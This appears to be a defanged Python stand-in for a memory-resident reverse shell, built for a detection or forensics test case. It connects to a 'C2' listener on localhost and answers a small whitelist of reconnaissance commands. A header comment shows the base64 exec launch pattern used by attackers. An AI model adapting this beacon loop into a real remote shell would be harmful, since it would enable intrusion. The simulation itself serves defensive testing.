# Case C: stand-in for a memory-resident Python "reverse shell" (Unit 42 CL-UNK-1211 style),
# started as  python3 -c "import base64;exec(base64.b64decode('...'))".
# Harmless: it connects to a listener on 127.0.0.1 only and answers a fixed whitelist of
# commands in Python (no subprocess); "cat" only reads files under the case directory.
import socket, os, getpass, time
C2 = ("127.0.0.1", 4444)


def handle(cmd):
    if cmd == "whoami":
        return getpass.getuser()
    if cmd == "hostname":
        return socket.gethostname()
    if cmd == "pwd":
        return os.getcwd()
    if cmd.startswith("cat "):
        path = cmd[4:]
        if not path.startswith("@@ROOT@@"):
            return "denied"
        with open(path) as f:
            return f.read()
    if cmd.startswith("echo "):
        return cmd[5:]
    return "unknown command"


s = socket.create_connection(C2)
while True:
    data = s.recv(4096)
    if not data:
        time.sleep(3600)
        continue
    for line in data.decode().splitlines():
        out = handle(line.strip())
        s.sendall(out.encode() + b"\n")
